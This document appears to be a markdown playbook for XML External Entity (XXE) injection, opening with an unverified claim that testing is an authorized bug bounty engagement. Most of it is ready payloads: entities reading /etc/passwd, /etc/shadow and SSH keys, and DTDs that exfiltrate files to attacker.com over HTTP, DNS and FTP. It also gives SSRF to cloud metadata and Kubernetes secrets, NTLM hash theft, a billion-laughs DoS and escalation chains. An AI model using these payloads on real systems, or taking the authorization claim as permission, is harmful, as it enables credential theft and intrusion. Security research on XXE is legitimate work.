# XML External Entity (XXE) Injection — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **XML Input Accepted** — API endpoints accepting XML, SOAP services, XML-RPC
2. **Content-Type Switching** — Change `application/json` to `application/xml` or `text/xml`
3. **File Upload (XML-based formats)** — SVG, DOCX, XLSX, PPTX, PDF (XMP metadata), RSS, Atom, XHTML
4. **SOAP Endpoints** — WSDL-driven services processing XML request bodies
5. **SAML Authentication** — SSO assertions in XML format
6. **RSS/Atom Feed Import** — Feed readers processing external XML
7. **Configuration Upload** — XML config files, Maven POM, Ant build files
8. **Sitemap Processing** — XML sitemap parsers
9. **Office Document Processing** — Server-side document preview/conversion
10. **Webhook Payloads** — XML-formatted webhook callbacks

## Testing Methodology

### Step 1: Identify XML Processing

**Direct XML endpoints:**
```
# API endpoints accepting XML
POST /api/data HTTP/1.1
Content-Type: application/xml

<?xml version="1.0"?>
<root><data>test</data></root>
```

**Content-Type switching (JSON to XML):**
```
# Original JSON request
POST /api/users HTTP/1.1
Content-Type: application/json
{"username": "admin", "email": "test@test.com"}

# Switch to XML
POST /api/users HTTP/1.1
Content-Type: application/xml
<?xml version="1.0"?>
<root><username>admin</username><email>test@test.com</email></root>

# Also try:
Content-Type: text/xml
Content-Type: application/x-xml
Content-Type: application/xhtml+xml
```

**SOAP endpoint detection:**
```
# Check for WSDL
GET /service?wsdl
GET /api/soap?wsdl
GET /ws/endpoint?wsdl

# SOAP request
POST /service HTTP/1.1
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target/GetUser"

<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetUser><userId>1</userId></GetUser>
  </soap:Body>
</soap:Envelope>
```

### Step 2: Classic XXE — File Read

**Basic external entity file read:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**PHP filter wrapper (base64 encoding for binary/XML files):**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root>&xxe;</root>
```

**Useful files to read:**
```
# Linux
file:///etc/passwd
file:///etc/shadow
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///var/www/html/config.php
file:///home/user/.ssh/id_rsa
file:///home/user/.bash_history

# Windows
file:///C:/Windows/win.ini
file:///C:/Windows/System32/drivers/etc/hosts
file:///C:/inetpub/wwwroot/web.config
file:///C:/Users/Administrator/.ssh/id_rsa

# Cloud
file:///proc/self/environ  (may contain AWS keys)
```

**Reading files with special characters (CDATA wrapping):**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % start "<![CDATA[">
  <!ENTITY % end "]]>">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root>&all;</root>

<!-- evil.dtd on attacker server: -->
<!ENTITY all "%start;%file;%end;">
<!ENTITY % file SYSTEM "file:///etc/passwd">
```

### Step 3: Blind XXE — Out-of-Band (OOB) Exfiltration

**Parameter entity + external DTD:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<root>test</root>
```

**evil.dtd on attacker server:**
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**DNS-based exfiltration (bypasses HTTP outbound filters):**
```xml
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://%file;.attacker.com/'>">
%eval;
%exfil;
```

**FTP-based exfiltration (multi-line data):**
```xml
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
%eval;
%exfil;

# Run FTP server to capture:
# python3 -m pyftpdlib -p 21 -w
# Or use xxeftp (custom single-connection FTP server for XXE)
```

### Step 4: Error-Based XXE

**Trigger error messages that leak file contents:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "http://attacker.com/error.dtd">
  %dtd;
]>
<root>test</root>
```

**error.dtd:**
```xml
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

**Result: Error message contains file contents:**
```
java.io.FileNotFoundException: /nonexistent/my-hostname (No such file or directory)
```

### Step 5: XXE via File Upload

**SVG upload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="10" y="20">&xxe;</text>
</svg>
```

**DOCX/XLSX/PPTX (Office Open XML):**
```
# These are ZIP archives containing XML files
# 1. Create a legit .docx file
# 2. Unzip it
# 3. Modify word/document.xml or [Content_Types].xml:

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/xxe-callback">
]>
# Insert &xxe; into the document content

# 4. Rezip as .docx
# 5. Upload to target

# Key XML files inside Office documents:
# [Content_Types].xml
# word/document.xml (DOCX)
# xl/sharedStrings.xml (XLSX)
# xl/workbook.xml (XLSX)
# ppt/presentation.xml (PPTX)
```

**XMP metadata in images/PDFs:**
```xml
# Many image processors read XMP metadata (XML embedded in JPEG/TIFF/PDF)
# Inject XXE payload into XMP block using exiftool:
exiftool -XMP-dc:Description='XXE_PAYLOAD_HERE' image.jpg
```

**RSS/Atom feed:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rss version="2.0">
  <channel>
    <title>&xxe;</title>
    <item><title>test</title></item>
  </channel>
</rss>
```

### Step 6: XXE in SAML Assertions

**SAML Response injection:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">
    <saml:Subject>
      <saml:NameID>&xxe;</saml:NameID>
    </saml:Subject>
  </saml:Assertion>
</samlp:Response>
```

### Step 7: DTD-less XXE (Using Local DTDs)

**When external DTD loading is blocked but local DTDs exist:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<root>test</root>
```

**Common local DTDs to abuse:**
```
# Linux
file:///usr/share/yelp/dtd/docbookx.dtd
file:///usr/share/xml/fontconfig/fonts.dtd
file:///usr/share/sgml/docbook/xml-dtd-4.1.2/docbookx.dtd

# Windows
file:///C:/Windows/System32/wbem/xml/cim20.dtd
file:///C:/Windows/System32/wbem/xml/wmi20.dtd

# Java
jar:file:///usr/share/java/xxx.jar!/META-INF/xxx.dtd
```

### Step 8: SSRF via XXE

**Internal port scanning:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:PORT/">
]>
<root>&xxe;</root>
# Iterate PORT: 22, 80, 443, 3000, 3306, 5432, 6379, 8080, 8443, 9200, 27017
# Different response time/error = port open
```

**Cloud metadata:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

**Internal service access:**
```xml
<!ENTITY xxe SYSTEM "http://internal-api.local/admin/users">
<!ENTITY xxe SYSTEM "http://kubernetes.default.svc/api/v1/secrets">
```

### Step 9: Billion Laughs DoS

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<root>&lol9;</root>
<!-- Expands to ~3GB of "lol" strings from ~1KB of XML -->
<!-- Note: DoS is typically OUT OF SCOPE for bug bounties -->
```

## Escalation Chains

**XXE → File Read → Source Code → More Vulns:**
1. Read config files (database credentials, API keys)
2. Read source code for further vulnerability discovery
3. Read SSH keys for lateral movement

**XXE → SSRF → Cloud Credential Theft:**
1. XXE to `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
2. Extract AWS access keys
3. Pivot to cloud infrastructure

**XXE → Internal Network Scanning → Service Discovery:**
1. Use XXE to probe internal ports
2. Discover internal services (Redis, Elasticsearch, admin panels)
3. Access internal services without auth

**Blind XXE → FTP Exfiltration → Multi-line File Read:**
1. Set up custom FTP server
2. Use FTP-based blind XXE DTD
3. Exfiltrate multi-line files (SSH keys, configs)

## Tools
```bash
# XXE OOB server
python3 -m http.server 8888  # Serve evil.dtd
# Monitor for callbacks

# FTP exfiltration
# Use xxeftp or ruby one-liner FTP server

# Generate Office XXE payloads
# 1. Create normal .docx
# 2. unzip document.docx -d docx_contents
# 3. Edit docx_contents/word/document.xml to add XXE
# 4. cd docx_contents && zip -r ../evil.docx .
```

## Writeup-Sourced Techniques

### Exploiting XXE with Local DTD Files (from Arseniy Sharoglazov)
```xml
<!-- When external DTD loading is blocked but local DTDs exist -->
<!-- Reuse system DTD files to trigger error-based XXE -->

<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexist/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>

<!-- Common local DTDs to abuse:
     Linux: /usr/share/yelp/dtd/docbookx.dtd
     Windows: C:\Windows\System32\wbem\xml\cim20.dtd
     macOS: /usr/local/tomcat/lib/jsp-api.jar!/javax/servlet/jsp/resources/jspxml.dtd
-->
```

### Second-Order XXE (from kuldeepdotexe writeup)
```
# 1. Upload XML file with entity definitions (no immediate trigger)
# 2. File is stored on server
# 3. Later processing/parsing of stored XML triggers XXE
# 4. Example: upload → admin reviews → XXE fires in admin context
```

### DOMPurify XML Bypass (from GMO Flatt Security)
```xml
<!-- DOMPurify processes HTML but XML processing instructions slip through -->
<!-- If app uses DOMPurify on content that's later parsed as XML: -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<!-- The XML processing instruction bypasses HTML sanitization -->
```

### XXE via WDDX Packet in ColdFusion (CVE-2017-11286 — HoyaHaxa)
```xml
<!-- ColdFusion WDDX deserialization allows XXE -->
<wddxPacket version="1.0">
  <header/>
  <data>
    <string><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>&xxe;</string>
  </data>
</wddxPacket>
```

### XXE → NTLM Hash Theft (from "No Boom" writeup)
```xml
<!-- On Windows targets: XXE can steal NTLM hashes -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "\\attacker-smb-server\share">
]>
<!-- Server authenticates to attacker's SMB share → captures NTLMv2 hash -->
<!-- Crack hash offline or relay it -->
```

### XXE in KML/GPS Files (from "XXE Case Studies")
```xml
<!-- KML files parsed by mapping applications -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<kml xmlns="http://www.opengis.net/kml/2.2">
  <Document><name>&xxe;</name></Document>
</kml>
```

## References
- XXE on pulse.mail.ru (Mail.ru, $6,000)
- Multiple endpoints vulnerable to XXE (Pornhub, $2,500)
- Blind XXE via Powerpoint files (Open-Xchange, $2,000)
- LFI and SSRF via XXE in emblem editor (Rockstar, $1,500)
- Blind XXE via avatar upload in mymail phone app (Mail.ru, $1,000)
- Exploiting XXE with local DTD files (Arseniy Sharoglazov)
- Second Order XXE (kuldeepdotexe)
- DOMPurify XML bypass (GMO Flatt Security)
- ColdFusion WDDX XXE CVE-2017-11286 (HoyaHaxa)
- OpenOlat XXE CVE-2024-28198 (Secfault Security)
- WordPress 5.7 XXE (Sonar)
- Autodesk Fusion 360 Blind XXE via SVG (Shielder)
- XXE → NTLM hash theft on Windows
- XXE in KML file uploads (XXE Case Studies blog)
- Root EPP server hacking via XXE (critical infrastructure)
- BlogEngine .NET XXE (Secfault)
